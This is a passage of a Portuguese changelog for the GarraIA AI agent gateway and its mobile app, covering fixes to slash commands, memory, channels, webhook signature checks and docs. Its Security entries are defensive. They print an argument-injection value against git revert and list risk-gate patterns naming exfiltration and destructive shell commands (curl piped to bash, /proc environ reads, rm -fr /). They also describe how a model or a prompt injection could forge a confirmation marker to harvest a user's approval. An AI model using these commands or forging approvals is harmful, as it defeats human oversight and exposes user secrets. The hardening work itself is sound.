- **Comandos com barra passam a funcionar pelo HTTP, e o app sugere ao
  digitar `/` (#1040).** No celular, `/help` voltava "nao ha comandos com barra
  registrados nesta instalacao" — alucinacao: o registry estava cheio (17
  comandos populados no boot), mas o unico call site de
  `CommandRegistry::dispatch` era o adapter do Telegram, e pelo HTTP o texto ia
  cru para o modelo. `POST /api/sessions/{id}/messages` despacha pelo registry
  quando o texto comeca com um nome registrado (desconhecido segue ao modelo,
  como antes; papel `User`, entao comandos de owner respondem "permission
  denied"; `/start`, que reivindica o dono da allowlist do Telegram, nem e
  aceito pelo HTTP). `CommandContext` ganha `session_id`, e os comandos de
  sessao (`/clear`, `/mode`, `/goal`) usam o id do HTTP quando existe. `GET
  /api/slash-commands` e o `commands` de `/api/capabilities` passam a listar o
  registry no papel do HTTP, em vez de uma tabela paralela de dois itens e da
  lista completa com comandos de owner. O dispatcher solta o lock do registry
  antes de executar (o `/help` le o registry de novo; um read segurado sobre
  outro read trava assim que um writer entra na fila) e `/model` valida o nome.
  No app,
  `SlashSuggestions` mostra chips dos comandos que casam com o prefixo digitado
  e os chips da tela Skills abrem o chat com o comando pronto.
- memoria: com `shared_continuity` ligado, o recall do agente passa a usar a
  chave de continuidade **no lugar** do escopo de sessao, e nao somada a ele.
  O store faz AND entre os dois filtros, entao a flag nao compartilhava nada:
  uma sessao nova so enxergava o que ela mesma tinha gravado sob a mesma
  chave. Com a flag desligada nada muda — o escopo por sessao continua
  valendo. (#1042)
- **Turno de streaming vazio deixa de virar bolha em branco no canal (#1048).**
  Quando o stream do provider terminava sem nenhum `TextDelta` e sem nenhuma
  ferramenta, o turno devolvia string vazia e o Telegram — como qualquer outro
  canal que passe pelo caminho de streaming — publicava uma mensagem em branco.
  O retry e o fallback de provider nao pegavam o caso: `stream_complete_with_
  fallback` devolve o stream **antes** de qualquer evento existir, e
  `is_retryable_error` so olha texto de erro, e aqui nao ha erro nenhum a
  olhar. A deteccao passou para o consumidor do stream: volta vazia refaz a
  rodada pelo caminho nao-streaming, que tem retry e fallback de verdade. O
  redo e limitado a um por turno, porque nenhuma guarda do loop conta volta
  vazia e sem o limite um provider mudo giraria sem parar. Turno inteiramente
  vazio, nos dois caminhos, termina em erro explicito, que o canal mostra, em
  vez de fingir que respondeu — mas so quando **nada** foi entregue: se o
  modelo ja mandou texto nas voltas anteriores, o turno encerra com o que ha,
  porque descartar resposta ja publicada seria pior que o bug original.
- **O ramo nao-streaming de dentro do turno de streaming parou de publicar um
  marcador interno como se fosse resposta (#1048).** Ali o vazio nao dava bolha
  em branco: dava `[no textual response provided by the model]`, em ingles, que
  o usuario le como resposta do modelo. `extract_text` continua devolvendo o
  marcador para quem precisa de uma `String` sempre, mas a decisao passou a
  usar a irma `extract_text_opt`, que preserva o "veio vazio". O `text_len` do
  log do batch tambem media o marcador, e passou a medir a resposta. O escopo
  e esse: o caminho nao-streaming **autonomo** (`process_message_with_agent_
  config`, que serve o app mobile, o `/ws`, o `/v1/chat/completions` nao-
  streaming e o chat REST) continua publicando o marcador, e sai num trabalho
  proprio.
- canais: `google_chat` deixa de escrever um `Default` que o clippy pede
  derivado, e `matrix` colapsa dois `if` aninhados. Os tres erros existiam
  desde sempre e nao apareciam porque nenhum job do CI compilava essas
  features — o step novo do `ci.yml` passa a compilar e testar as cinco que
  faltavam (`google_chat`, `teams`, `matrix`, `irc`, `voice`). (#1050)
- `GET /api/channels` parou de reportar os quatro canais push (WhatsApp,
  Google Chat, Teams, LINE) como `offline` num gateway saudavel. Canal push
  nao entra no `ChannelRegistry` por desenho — vira estado da rota
  `/webhooks/*` —, entao derivar status do registry dava `offline` eterno.
  O `KNOWN_CHANNELS` ganhou uma coluna `kind` (`Pull` | `Push`) e o status
  dos push passa a vir das listas que de fato subiram, e nao do arquivo de
  config: um canal configurado mas recusado no boot continua aparecendo
  como `offline`, que e a verdade. (#1079)

### Security
- learning: o `sha` do corpo de `POST /api/learning/skills/{name}/rollback`
  passa a ser validado (hexadecimal, 7 a 40 caracteres) antes de virar
  argumento do `git`. Ate aqui o valor ia cru para o `git revert`, num modulo
  que e auth-free por politica: nenhum shell esta envolvido, mas o `git` le um
  valor comecando com `-` como **opcao**, e um `POST` com
  `{"sha": "--output=/caminho"}` truncava aquele arquivo para zero byte. O
  mesmo valor tambem derrubava a task com `end byte index 8 is not a char
  boundary` quando um caractere multi-byte caia na fronteira que o `short_sha`
  fatia. Recusa fail-closed: nenhum processo e criado com valor invalido, e a
  resposta 400 nao ecoa o que foi recusado (#1086).
- learning: `git add` passa a separar o caminho com `--`, para que um caminho
  nunca possa ser lido como flag. Medido em git 2.43.0, o mesmo separador
  **nao** defende o `git revert` — ele repassa ao parser de revisoes o que nao
  consumiu, e `--output=` continua valendo depois do `--`. Ele fica ali por
  consistencia, e a validacao de formato e a unica barreira daquele call site;
  esta escrito assim no codigo, para ninguem relaxar a validacao confiando
  numa camada que nao existe (#1086).
- gateway: com `gateway.api_key` configurada, as rotas `/api/*` passam a
  exigir `Authorization: Bearer`. Antes a chave valia so no handshake do
  `/ws`, e todo o REST — sessoes, memoria, providers, logs, diagnosticos —
  respondia a qualquer um que alcancasse a porta, o que num gateway em
  `0.0.0.0` e a rede inteira. Ficam abertas `/api/health`,
  `/api/capabilities` e `/api/auth-check`, que o onboarding do app e o
  console consultam antes de haver chave. Sem chave configurada nada muda.
  A comparacao de token do `/ws` deixa de sair cedo por comprimento, que
  entregava um oraculo de tamanho por tempo de resposta. (#1045)
- teams: o `serviceUrl` que decide para qual host a resposta vai — com o
  bearer do bot junto — vinha do corpo da requisicao e era usado sem
  verificacao. Agora ele so vale se casar com a claim `serviceurl` assinada
  pela Microsoft no proprio token, e o POST de saida ainda passa pelo
  `garraia_common::ssrf` (https-only, faixas publicas, IP pinado), que barra
  169.254.169.254 e a rede interna mesmo para uma URL legitimamente assinada.
  O `conversation_id`, que tambem vem do corpo, passou a ser percent-encodado
  em vez de concatenado no caminho. O canal nao tinha rota ate agora, entao
  nenhuma instalacao esteve exposta. (#1050)
- **A assinatura do webhook do LINE passa a ser verificada de verdade (#1051).**
  `validate_signature` era um stub com `TODO` que devolvia `true` para qualquer
  entrada: quem descobrisse a URL do webhook podia forjar mensagem como se
  viesse do LINE, porque essa assinatura e a unica prova de autenticidade que o
  protocolo oferece. O modulo novo `line_channel::signature` implementa o
  contrato real — `Base64(HMAC-SHA256(channel_secret, corpo_cru))` comparado com
  o header `X-Line-Signature` em tempo constante (`subtle::ConstantTimeEq`),
  sobre a mesma pilha RustCrypto ja usada em `garraia-auth` e `garraia-storage`.
  Base64, nao hex: um digest de 32 bytes da 44 chars em Base64 e 64 em hex, e o
  formato errado recusaria toda requisicao legitima. `LineChannel::new` passou a
  devolver `Result` e recusa `channel_secret` vazio, entao o canal nao chega a
  existir sem o segredo — a checagem fica no construtor, e nao no bootstrap,
  para que nenhum wiring futuro consiga pular. O canal LINE continua sem chegar
  ao gateway (#1050), entao o impacto hoje e nulo; isto e a precondicao que
  faltava para liga-lo.
- **A verificacao de assinatura do LINE deixa de aceitar segredo so com
  espacos (#1051).** O construtor `LineChannel::new` recusa `channel_secret`
  em branco desde o PR #1057, mas `line_signature::verify_signature` media
  "vazio" com `is_empty()` em vez de `trim().is_empty()`. As duas discordavam,
  e a mais fraca era justamente a exportada: `verify_signature` e API publica
  reexportada, e `ChannelConfig.settings` e um mapa nao-tipado, entao um
  `channel_secret = "   "` no TOML passava pela config e a funcao validava
  contra essa chave — que qualquer um reproduz. O impacto hoje segue nulo (o
  canal LINE nao chega ao gateway, #1050), mas quem escrever o handler do
  webhook chamaria a funcao direto, e nesse dia o teatro seria real.
- O webhook do WhatsApp passa a verificar a assinatura `X-Hub-Signature-256`
  (HMAC-SHA256 do app secret sobre os bytes crus do corpo). Ate aqui
  `POST /webhooks/whatsapp` aceitava qualquer requisicao, num canal que ja
  estava ligado em producao: quem descobrisse a URL podia mandar mensagem como
  qualquer numero, gastar token do provider a cada POST, forjar um `from` da
  allowlist e, numa instalacao nova, reivindicar o papel de owner. Um canal sem
  `app_secret` agora e recusado no boot em vez de subir em modo degradado
  (#1070).
- Com mais de um canal WhatsApp configurado, quem atende passa a ser o canal
  que **assinou**, e nao o que o `metadata.phone_number_id` do corpo aponta.
  O roteamento por corpo deixava quem conhecesse o app secret de um canal
  assinar um corpo apontando para outro e receber a resposta enviada com o
  `access_token` do outro — escalada entre canais a partir da credencial de
  menor valor. Um corpo assinado que reivindica o numero de outro canal
  configurado agora e descartado (#1070).
- O `hub.verify_token` do handshake `GET` do WhatsApp passou a comparacao em
  tempo constante sobre digests SHA-256 dos dois lados, o que tambem para de
  vazar o comprimento do token configurado pelo tempo de resposta (#1070).
- **Hardening do BashTool e do safety_gate: tier de risco fail-closed e
  isolamento de ambiente (#1075).** O tier de risco do bash deixa de
  auto-executar quando nao ha canal de confirmacao: com
  `tool_confirmation_enabled: false` (MCP `garra_agent`, heartbeats), um
  comando sensivel e BLOQUEADO; com confirmacao habilitada (gateway/
  Telegram), continua pedindo aprovacao como antes. Em modo fail-closed o
  flag `is_confirmation_approved` e ignorado: ele vem do historico da
  conversa (marcador `[CONFIRM_REQUIRED]`) e pode ser contaminado pela
  saida do modelo. `run_tests` segue a mesma regra — sem canal de
  confirmacao, e bloqueado (npm/cargo scripts sao codigo arbitrario).
  O `is_risky` ganha normalizacao de whitespace (mata o bypass
  `rm  -rf` por substring), deteccao program-aware POR SEGMENTO de
  metacaracteres com resolucao de wrappers (`sudo curl`, `env VAR=x cargo
  test`, `timeout 10 curl`; subcomandos mutantes de git/systemctl/docker/
  kubectl/helm/terraform/npm/cargo, `deploy`), programas exfiltraveis
  (`curl`, `wget`, `ssh`, `env`, `printenv`, ...), interpolacao de env
  (`$(env)`, backticks), pipe para shell sem espaco (`curl x|bash`),
  leitura de procfs (`/proc/*/environ`), `rm` destrutivo token-aware
  (`rm -fr /`, `-f -r`, `--recursive`), `find -delete`, `dd of=`,
  desembrulho recursivo de `sh -c '...'` e gating de
  `python3 -c`/`perl -e`; consequencia visivel: TODO `git push` e
  `curl`/`wget` agora passam pelo tier de confirmacao. No unix, os filhos
  de bash, git_diff, code_review e repo_search herdam apenas
  `PATH/HOME/LANG/LC_ALL/TERM/USER` do processo pai (a politica vive em
  `garraia-common::safety_gate::allowed_child_env`), o bash roda no
  `working_dir` da sessao via `current_dir` e o `git diff` usa
  `--no-ext-diff` contra `.git/config` plantado — o canal de heranca de
  env para segredos do pai esta fechado; leitura direta de
  `/proc/<pid>/environ` por mesmo UID passa pelo tier de risco (padrao
  `environ`), mas so um sandbox real a fecha por completo (follow-up).
  No Windows o scrub fica desligado (PowerShell precisa do proprio
  ambiente).
- A aprovacao humana de um comando de risco passou a valer para O COMANDO
  aprovado, e nao para o turno inteiro. Antes o `ok` do usuario ligava um
  booleano que qualquer tool call daquele turno consumia: o modelo pedia
  confirmacao para um `ls -la`, recebia o `ok`, e executava outra coisa em
  seguida. Cada pedido agora carrega a impressao digital de
  `(ferramenta, assunto)` e a ferramenta so honra a aprovacao que bate com o
  que ela esta prestes a fazer (#1078).
- O marcador de pedido de confirmacao deixou de ser aceito quando vem do
  TEXTO do modelo. Um modelo com saida nao sanitizada escrevia o marcador na
  propria narracao, plantava um pedido que nunca existiu e colhia o `ok`
  inocente do usuario na mensagem seguinte. So resultado de ferramenta cria
  pedido, porque e a ferramenta que o emite (#1078).
- A impressao digital do pedido de confirmacao passou a ser um HMAC com chave
  aleatoria por processo, e nao um hash de entradas publicas. Restringir o
  marcador a resultado de ferramenta fecha o texto do modelo, mas nao fecha o
  resultado de uma ferramenta que devolve conteudo de terceiro: uma pagina
  buscada pelo `web_fetch`, um arquivo lido pelo `file_read`, a resposta de um
  servidor MCP. Com hash simples o atacante pre-computava o marcador de um
  comando escolhido por ele, servia junto de uma injecao de prompt, e colhia o
  "ok" do usuario. Sem a chave, conteudo de terceiro nao cunha marcador que
  bata com comando nenhum (#1078).
- O gate de comandos passou a cobrir os fake-negativos que o #1075 deixou
  documentados como residuo. Script-file num shell ou interpretador
  (`bash payload.sh`, `python3 script.py`, `python3 -m modulo`) e codigo que
  o gate nao consegue ler e agora exige confirmacao, como o `-c` inline ja
  exigia. `xargs -a arquivo curl` deixou de esconder o programa atras do
  caminho do arquivo, e o mesmo defeito atingia `sudo -u root curl`. `awk`
  com `system()` ou pipe para comando, e o `e`/`w` do GNU sed, entram pelo
  script em vez de passarem por ferramenta de texto. `find` com
  `-exec`/`-ok`/`-delete`, `nc`/`ncat` sem flag, e os verbos de exfiltracao
  de `aws`/`az`/`gcloud`/`gsutil` tambem entraram. Nada disso e substring
  novo no DENY_LIST: sao regras por programa, com o script tokenizado com
  aspas respeitadas, e cada uma tem teste do falso positivo que ela nao pode
  causar (#1078).
- Duas portas laterais do mesmo buraco de script-file tambem fecharam:
  `bash < payload.sh` (o `<` e metacaractere, o split partia ali e o segmento
  que sobrava era um shell sem operando) e a forma longa dos flags de wrapper
  que levam valor (`sudo --user root curl` resolvia o programa como `root`, e
  o `curl` nunca era avaliado; so a forma curta `-u` estava coberta) (#1078).

## [0.4.0] - 2026-09-07

Garra Mobile vira produto: a v0.4.0 e a primeira release em que o app
Android (`apps/garraia-mobile`) deixa de ser um cliente da cloud e passa a
ser a interface local-first da ADR 0016 — runtime no proprio aparelho
(Termux), num PC da rede ou no Garra Cloud, com a home do design de
referencia e o APK publicado como asset. O CI ganhou o workflow `mobile.yml`
e o download do Swagger UI foi endurecido em todos os jobs que compilam o
gateway, depois de o E2E cair em `main` no dia do corte da v0.3.9.

### Added
- **Garra Mobile v0.4.0: home local-first e o app deixa de ser so cliente da
  cloud (ADR 0016, amendment 2026-09-07).** `apps/garraia-mobile` ganha o
  design system Garra Neon (Inter + JetBrains Mono bundladas, marca vetorial
  do lobo em `CustomPainter`, sem PNG binario), a home da referencia — header,
  saudacao, dois cards de status alimentados por `GET /api/health`, seis tiles
  (Chat, Memory, Skills, Files, Agents, Automations), Quick Actions e bottom
  nav — e uma camada `lib/runtime/` (`GarraConnection`) com tres modos:
  *On this phone* (Termux em `127.0.0.1:3888`), *Another Garra* (URL na LAN +
  `gateway.api_key` opcional no `flutter_secure_storage`) e *Garra Cloud* (o
  cliente JWT antigo). O onboarding pede nome e runtime e nao exige login nos
  modos local/LAN; o gate do router passou de "tem JWT?" para "tem runtime
  configurado?". Telas novas de Memory, Skills, Files, Agents, Providers,
  Activity, Notifications e Profile consomem so endpoints que o gateway ja
  expoe (`/api/memory/*`, `/api/learning/skills`, `/api/projects`,
  `/api/modes`, `/api/mcp`, `/api/providers`, `/api/sessions`, `/api/logs`).
- **Negociacao de capabilities entre app e gateway.** `GET /api/capabilities`
  passa a anunciar `memory`, `learning-skills`, `projects` e `modes`
  (`capabilities.rs::feature_flags`, aditivo, com teste que trava o contrato); a
  home marca como *Unavailable* qualquer tile cuja feature o runtime nao
  anuncia. `automations` fica ausente de proposito — o gateway nao expoe API
  de scheduling, e o tile diz isso em vez de fingir.
- **APK no CI e na Release.** Workflow `mobile.yml` (`flutter analyze` +
  `flutter test` + APK como artefato em PRs que tocam o app) e job best-effort
  `build-android-apk` no `release.yml` publicando `garraia-mobile-android.apk`
  + `.sha256` — asset aditivo, nada que o `garra update` resolve muda.
  Assinado com os secrets `ANDROID_KEYSTORE_*` quando existirem, senao com a
  keystore de debug do runner (o job avisa com `::warning::`).

### Changed
- **Garra Mobile migra para Riverpod 3 (`riverpod_generator` 4) e sobe
  `record` para 6.2.1.** O `riverpod_generator` 2.6.x prendia o `analyzer` na
  linguagem 3.9 e a codegen morria em Dart >= 3.13 com `Missing implementation
  of visitDotShorthandPropertyAccess`; `custom_lint` e `riverpod_lint` sairam
  (contradizem-se em `analyzer_plugin`; `flutter_lints` segue como gate). O
  `record` 5.1.2 resolvia `record_web` e `record_platform_interface`
  incompativeis e quebrava `flutter build web`. Flutter fixado em 3.47.2 no
  CI e o `pubspec.lock` reresolvido contra ele. A versao do app passa a ter
  fonte unica (`lib/app_version.dart`, com teste contra o `pubspec.yaml`) —
  antes havia tres (`0.2.1+2`, `v0.1.0 (Alpha)` na tela de Settings, `0.1.0`
  no sync).
- **Download do Swagger UI endurecido em todo job que compila o gateway
  (GAR-822, segunda rodada).** O `build.rs` do `utoipa-swagger-ui` baixa o
  zip em tempo de compilacao e de vez em quando recebe corpo truncado
  (`InvalidArchive("Could not find EOCD")`); o fix anterior cobria so `test` e
  `msrv`, e em 2026-09-07 foi o job E2E que caiu em `main`. Um composite
  action (`.github/actions/swagger-ui-cache`) pre-baixa com retry, verifica
  que o arquivo e um zip valido mesmo em cache hit, e e usado em `clippy`,
  `coverage`, `build`, `android`, `e2e`, `playwright`, `test`, `msrv` e em
  todos os jobs de build do `release.yml` — inclusive o `cross` do
  linux-arm64, via zip dentro do workspace e `passthrough` no `Cross.toml`.

### Fixed
- **Garra Mobile: transcricao de voz apontava para um endpoint que nao
  existe.** O app chamava `POST /api/voice/transcribe`; o gateway expoe
  `POST /api/stt` (`voice_handler.rs`). Corrigido no cliente cloud e na
  `GatewayConnection`.
- **Garra Mobile: o build Android so funcionava numa maquina.**
  `android/gradle.properties` fixava `org.gradle.java.home=C:/Program
  Files/Java/jdk-23`, o que derrubava qualquer build Linux/macOS/CI antes de
  o Gradle iniciar. Removido (o JDK vem de `JAVA_HOME`). No mesmo passe:
  `MainActivity` passa a estender `FlutterFragmentActivity` (exigencia do
  `local_auth`), o splash deixa de ser branco num app que so tem tema escuro,
  as permissoes que os plugins declarados exigem (`RECORD_AUDIO`, `CAMERA`,
  `POST_NOTIFICATIONS`, `USE_BIOMETRIC`, `ACCESS_NETWORK_STATE`) entram no
  manifest, e os deep links `garraia://chat/<id>` e `garraia://session/<id>`
  que o router ja tratava ganham o intent-filter que faltava.
- **Os documentos da raiz contradiziam o produto em cinco pontos, conferidos
  contra o binario e o codigo.** Os dois READMEs diziam que um subcomando
  `garra memory` "esta no roadmap" — ele existe desde o #950/#953, com dez
  subcomandos, e ganhou o `add` no #958. O `README.pt-BR` ainda atribuia a API
  do gateway operacoes de "adicionar" e "exportar" que ela nao tem: as rotas
  reais sao `GET /api/memory/recent`, `GET /api/memory/search` e
  `DELETE /api/memory`, tres e nao cinco.
- **O `AGENTS.md` declarava `rust-version = "1.94"`;** o `Cargo.toml` diz
  `1.95`. E mandava rodar `cargo test --workspace` sem excluir o
  `garraia-desktop`, cujo `build.rs` precisa de GTK/glib e de um sidecar do
  Windows que uma maquina limpa nao tem — seguir o arquivo ao pe da letra
  falhava em algo que nao era a mudanca de quem seguia. O `CONTRIBUTING.md`
  repetia o mesmo comando.
- **O `CONTRIBUTING.md` nao mencionava o `changelog.d/`,** que e obrigatorio em
  todo PR desde o #973 e existe justamente para dois PRs paralelos nao
  colidirem na secao `[Unreleased]`. Ganhou passo proprio, com a razao junto.
- A tabela de "Politicas de Ferramentas" dos modos era **aspiracional** ate a
  v0.3.9: a `ToolPolicy` era declarada e nunca verificada no executor (#988).
  Os dois READMEs agora dizem desde quando ela vale, e o que valia antes.
- `ROADMAP.md` e `TODO.md` reancorados na v0.3.9 e em zero issues abertas; o
  `CLAUDE.md` registra o invariante novo do corpo de release e a armadilha de
  `.gitignore` sem ancora que engoliu o `scripts/release/notes.py`.
- **O titulo do README voltou a ser um `<h1>`.** O #1021 fechou o seletor de
  idioma como `</p` sem o `>`, e o tokenizador HTML, ao procurar o fim daquela
  tag, engolia o `<h1 align="center">` inteiro da linha seguinte: "GarraIA"
  passava a ser texto solto e sem centralizacao na capa do repositorio. Um
  caractere devolvido; a remocao do logo, que foi decisao do #1021, fica.
- **O `deep-research-report.md` renderizava 98 blocos de lixo.** O documento
  entrou no repositorio em 2026-04-13 com os marcadores internos de citacao da
  ferramenta que o gerou ainda embutidos — sequencias delimitadas por
  caracteres da Private Use Area do Unicode (U+E200/E201/E202), que o GitHub
  desenha como tofu e nenhum leitor consegue seguir: `turn1search3` referencia
  um resultado de busca efemero da sessao que produziu o texto, morto desde
  entao. Eram 93 marcadores de citacao, removidos.
- Os outros 5 marcadores eram de tipo diferente e **envolviam texto de
  verdade**: apagar os spans sem olhar teria excluido as palavras `Brasil`,
  `ANPD`, `Uniao Europeia`, `NIST` e `European Data Protection Board` das
  frases em que aparecem. Foram substituidos pelo nome de exibicao. A
  conferencia foi por palavra: 5066 antes, 5066 depois, zero diferencas.
- O relatorio ganhou um **cabecalho de contexto** que ele nunca teve. Nao tinha
  data nem status, e o `CLAUDE.md` o importa como "base arquitetural da Fase
  3" — o que convidava a ler como especificacao viva uma pesquisa de abril. O
  cabecalho diz o que ele e, de quando e, que o ADR vence onde divergirem, e
  quais dos "itens nao especificados" ja foram decididos (ADR 0003, 0004 e
  0005).
- **Sete links relativos apontavam para arquivos que nao existem.** Cinco eram
  para `benches/database-poc/`, o PoC removido em 2026-08-16 pelo #814 — que
  ja tinha estabelecido o tratamento ("links mortos viram mencao historica"),
  mas corrigiu README e ROADMAP e deixou passar o ADR 0003, onde estava a
  maioria deles. A tabela B1-B5 continua reproduzida no proprio ADR, entao
  nenhum numero se perdeu; os arquivos seguem recuperaveis em `2188751^`.
- Os outros dois eram do ADR 0009, para `plans/0116a-*` e `plans/0116b-*`.
  Conferido: esses planos **nunca existiram** em ponto nenhum da historia do
  repositorio. Viraram nome de registro, com ponteiro para o plano que existe.
- `docs/src/SUMMARY.md`, o indice do mdBook, mandava para `./installation.md`
  e `./configuration.md`; os dois arquivos vivem em `docs/`, nao em
  `docs/src/`. As paginas "Instalacao" e "Configuracao" do livro sairiam
  vazias. Corrigido para `../`, que e o que o proprio SUMMARY ja usa para a
  persona da Hera. Mesmo erro em `docs/src/continue-modes.md`.

### Security
- **Garra Mobile: cleartext deixa de ser global e o cloud passa a exigir
  HTTPS.** `android:usesCleartextTraffic="true"` foi trocado por um
  `network_security_config.xml`: HTTP continua permitido na base — o runtime
  local-first e `http://127.0.0.1` ou `http://192.168.x.x`, e o Android nao
  aceita faixas CIDR em `domain-config` — mas `garraia.org` e subdominios
  ficam `cleartextTrafficPermitted="false"`, entao um `http://` acidental
  para o cloud falha em vez de rebaixar em silencio. A `gateway.api_key` do
  modo LAN vive so no `flutter_secure_storage` (teste garante que nunca cai
  em `SharedPreferences`), e chaves de provider continuam no runtime, nunca
  no telefone — enquanto o runtime for outro app (UID do Termux != UID do
  app), o Keystore do app nao alcanca o cofre do Garra.
- **Garra Mobile: backup do Android desligado e cookie de sessao so onde
  faz sentido.** `android:allowBackup="false"` no manifesto — as
  `SharedPreferences` guardam a URL do runtime e o `session_id` do gateway,
  e o auto-backup / `adb backup` os copiaria para fora do aparelho sem ganho
  nenhum (refazer o onboarding leva trinta segundos). A `CloudConnection`
  deixa de herdar o replay do cookie `garraia_session`: no cloud a unica
  credencial e o JWT e `POST /api/sessions` nunca e chamado, entao um cookie
  ali so poderia ter sido plantado por uma resposta hostil. O onboarding
  avisa quando o endereco LAN e `http://` puro, e a fila offline passou a
  falar com o runtime diretamente (sessao persistida) em vez de acordar o
  notifier do chat, que e autoDispose e pode nao existir sem tela aberta.

## [0.3.9] - 2026-09-07

A v0.3.9 foi preparada em 2026-09-05 e nunca chegou a ser publicada — nao
houve tag. O que estava pronto naquele dia ficou, e o que entrou depois entrou
junto: esta secao e a soma das duas coisas.

**O que ja estava pronto em 05/09.** Dois lotes de retorno de campo do mesmo
usuario da v0.3.6/v0.3.7 (Samsung A16 / Android 13 / Termux, com o Garra
orquestrado pelo Hermes via MCP): issues #920-#925 (PRs #926/#927/#931/#932) e
#928-#930 (#945/#946), mais a persona da Hera (#966). Como nos lotes
anteriores, a verificacao mudou o diagnostico da maioria dos relatos — o
detalhe esta no corpo de cada PR — e achou um bug de seguranca que ninguem
reportou (#945).

**O que entrou de 05/09 a 07/09.** 48 issues e PRs, de #933 a #1012, em tres
frentes:

- **Trilha B — Garra Terminal UX v2** (epico #944, fechado): eventos de
  ferramenta visiveis no terminal, Markdown renderizado sem parar o streaming,
  superficies de status (`/status`, `/tools`, `/logs`), `garra logs`, e o fim
  da cor incondicional — `garra chat 2>/dev/null | cat` nao carrega mais
  escape ANSI.
- **Trilha C — memoria semantica** (#948-#965): isolamento de tenant no
  caminho KNN, embeddings confiaveis, `garra memory` com `add`/`reindex`/
  `backup`/`pin`/`ttl`, retencao, metricas, e um benchmark de qualidade de
  recall em portugues.
- **Bloco de modos** (#979-#988): a `ToolPolicy` era declarada e **nunca
  verificada no executor** — modos anunciados como somente-leitura nao
  bloqueavam `file_write` nem `bash`, so pediam no prompt. Agora a politica
  vale na execucao.

**O padrao que atravessa o lote** e uma classe so de defeito: *restricao
declarada que ninguem aplica*. A `ToolPolicy` dos modos (#988), o `tools:` de
agente nomeado que o A2A ignorava (#965), o `X-User-Id` que decidia identidade
numa rota sem auth (#1012), o `continuity_key(_user_id)` que sugeria escopo por
pessoa e devolvia um barramento global. Cada um prometia uma propriedade que o
codigo nao entregava.

Junto vieram tres documentos que contradiziam o binario, corrigidos ao serem
conferidos contra ele: o `retriever` (#964), o `docs/src/memory.md` (#963) e a
pagina `docs/memory.md`, para onde o wiki do projeto aponta duas vezes e que
ainda descrevia comandos inexistentes.

### Added

- **`IntegrityReport.entries_missing_model` e o teste de dimensao divergente
  fecham a #960.** O contador conta entradas COM vetor e SEM
  `embedding_model` — o legado de antes do #954, que perde o eixo semantico
  (0.7 do score) sempre que o recall chega com modelo definido, sem nenhum
  aviso no caminho SQL; um `debug!` por recall complementa, contando os
  candidatos rebaixados por modelo divergente. A reindexacao (#953) zera essa
  fila. O teste novo garante que vetor de tamanho diferente do da tabela nao
  entra e que a recusa nao deixa rastro no `vec_id_map` — com ele, os quatro
  testes de integridade que a issue propos estao no lugar (os outros tres
  vieram no #971).
- **`MemoryStore::integrity_report()` (#960).** Conta entradas com/sem
  embedding (a fila de reindexacao do #953), linhas por tabela vetorial e
  mapeamentos orfaos — a verificacao que em 2026-09-05 precisou de script
  externo (7.101 entradas vs vetores) vira uma chamada. Base do futuro
  `garra memory stats` (#950). `in_memory_with_vectors()` liga o caminho KNN
  em testes; 7 testes novos cobrem isolamento, mistura de modelos, orfaos e
  idempotencia da delecao.
- **Health check do provider de embeddings no boot (#951).** O
  `health_check()` existia no trait desde sempre e **nunca era chamado**: o
  boot logava "configured ollama embedding provider" e seguia, mesmo com o
  Ollama desligado. Agora o boot pergunta e avisa alto quando nao ha resposta,
  dizendo o que vai acontecer (memorias novas sem vetor, recall textual) e o
  que fazer depois (reindexar). Avisa, nao derruba: memoria semantica e
  opcional, e recusar subir por causa dela deixaria o usuario sem chat nenhum.
  `AgentRuntime::embedding_provider()` expoe o provider ativo — a mesma porta
  que a reindexacao da CLI (#953) vai usar.
- **O terminal mostra o que o agente esta fazendo, ferramenta por ferramenta
  (#937).** Ate aqui a execucao de ferramenta era invisivel no `garra chat`:
  o usuario via o indicador de atividade e, minutos depois, a resposta pronta —
  sem saber se o agente estava lendo um arquivo, rodando `cargo test` ou parado.
  Agora cada chamada aparece em duas linhas compactas: `● Bash cargo test` ao
  comecar e `└─ 148 passed · 6.3s` ao terminar, com glifo e cor diferentes na
  falha (`× Bash └─ error: exit 101 · 4.2s`). Saida longa **nao** e despejada:
  vira a primeira linha mais a contagem das outras.

  Por baixo, o `garraia-agents` ganha `TurnEvent` e `TurnSink`. O runtime
  passa a contar o turno inteiro — texto e ciclo de vida de ferramenta — num
  canal so, o que preserva a ordem entre os dois (dois canais nao garantiriam,
  e o agente intercala texto e ferramenta no mesmo turno). Os sete consumidores
  que so querem texto — Telegram, Slack, Discord, WhatsApp, `openai_api`,
  `parrot_ws` e o `garra ask` — ficam intactos: num sink de texto os eventos de
  ferramenta sao descartados na origem.

  O resumo do input e o do output passam por `redact_secrets` **antes** de
  virar evento, e nao no renderer: qualquer consumidor futuro herda a garantia
  sem precisar lembrar dela.

- **O indicador de atividade volta depois que a ferramenta termina (#937).**
  Ele parava no primeiro token e nao voltava mais, entao o tempo em que o
  modelo pensa **depois** de uma ferramenta era prompt morto de novo. Faltava
  o evento para ouvir; agora existe. O rotulo `Garra` continua saindo uma vez
  so por turno.

- **O redactor de segredos aprendeu os segredos de terceiro (#937).** Ate aqui
  ele so via log, onde aparecem as chaves que o proprio GarraIA usa — Anthropic,
  OpenAI, Slack, Discord. Com os eventos de ferramenta ele passou a ver
  **comando que o agente monta**, e ali entra credencial que o usuario deu no
  contexto. Foram acrescentados: PAT do GitHub (classico e fine-grained), JWT,
  access key da AWS (fixa e temporaria), token de bot do Telegram e senha
  embutida em connection string (`postgres://user:senha@host`). Como o
  `redact_secrets` e o mesmo que o `RedactingWriter` usa, todo log do projeto
  ganhou a cobertura junto. O que ele continua **nao** cobrindo, e esta escrito
  no codigo: segredo sem formato reconhecivel, como `--password minhasenha` —
  um regex que tentasse pegar "o argumento depois de --password" erraria mais
  do que acertaria.
- **`/tool` mostra a saida inteira de uma chamada de ferramenta (#938).** O
  #937 reduziu cada chamada a uma linha, o que deixou a conversa legivel — mas
  resumo bom e resumo que esconde coisa, e esconder sem dar como reaver e so
  perder: quando o `cargo test` diz "Failed" e o resumo mostra a primeira
  linha, a causa costuma estar na linha 300. Agora cada linha de ferramenta
  termina com um numero (`#7`) e `/tool 7` mostra a saida completa; `/tool`
  sozinho lista o que esta guardado. O numero e curto de proposito porque
  aparece em toda linha, e ele existe porque sem ele o `/tool <n>` do `/help`
  seria instrucao sem como ser seguida.
- **Indices nao sao reusados.** Numerar por posicao faria `/tool 3` significar
  coisas diferentes conforme outras chamadas acontecessem — o usuario le "3" na
  tela, roda mais um comando e recebe outra saida sem nada indicando a troca.
  Sao monotonicos, e pedir uma entrada ja descartada diz que ela expirou em vez
